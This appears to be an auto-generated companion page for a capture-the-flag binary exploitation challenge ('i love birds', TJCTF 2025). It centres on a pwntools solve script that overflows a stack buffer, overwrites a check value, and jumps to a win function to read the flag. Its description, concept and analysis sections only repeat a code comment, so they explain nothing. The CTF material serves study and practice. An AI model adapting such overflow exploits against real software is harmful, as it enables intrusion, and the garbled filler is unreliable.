# i love birds

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0CD2BDA1746FFA78`
> Repository: TJCSec/tjctf-2025-challenges
> Original path: pwn/i-love-birds/solve.py
> Source: https://github.com/TJCSec/tjctf-2025-challenges/blob/1dac2f95c76973c01d6931753334cbc63e2aeaef/pwn/i-love-birds/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Tjctf 2025 Challenges
**Difficulty:** 

## Description

context.log_level = 'debug'  # for verbose logs

## Concept

context.log_level = 'debug'  # for verbose logs

## Objective

Use the documented i love birds script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- i love birds
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

context.log_level = 'debug'  # for verbose logs

**Expected:** The script's inputs and assumptions match the target.

### exploitation: i love birds

Run the documented i love birds script with challenge-specific values.

```python
from pwn import ELF, context, remote, p64

context.binary = elf = ELF('./birds')
# context.log_level = 'debug'  # for verbose logs

p = remote("tjc.tf", 31625) #process(elf.path)

payload  = b'A' * 76
payload += p64(0xDEADBEEF)
payload += b'B'*4
payload += p64(0x4011c0)
payload += p64(0xA1B2C3D4)
payload += p64(0x0)
payload += p64(elf.symbols['win'])

p.sendlineafter("Prove me wrong!\n", payload)
p.sendline("cat flag.txt")
print(p.recv())
p.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `TJCSec/tjctf-2025-challenges`
- Path: `pwn/i-love-birds/solve.py`
- Commit: `1dac2f95c76973c01d6931753334cbc63e2aeaef`
- URL: https://github.com/TJCSec/tjctf-2025-challenges/blob/1dac2f95c76973c01d6931753334cbc63e2aeaef/pwn/i-love-birds/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
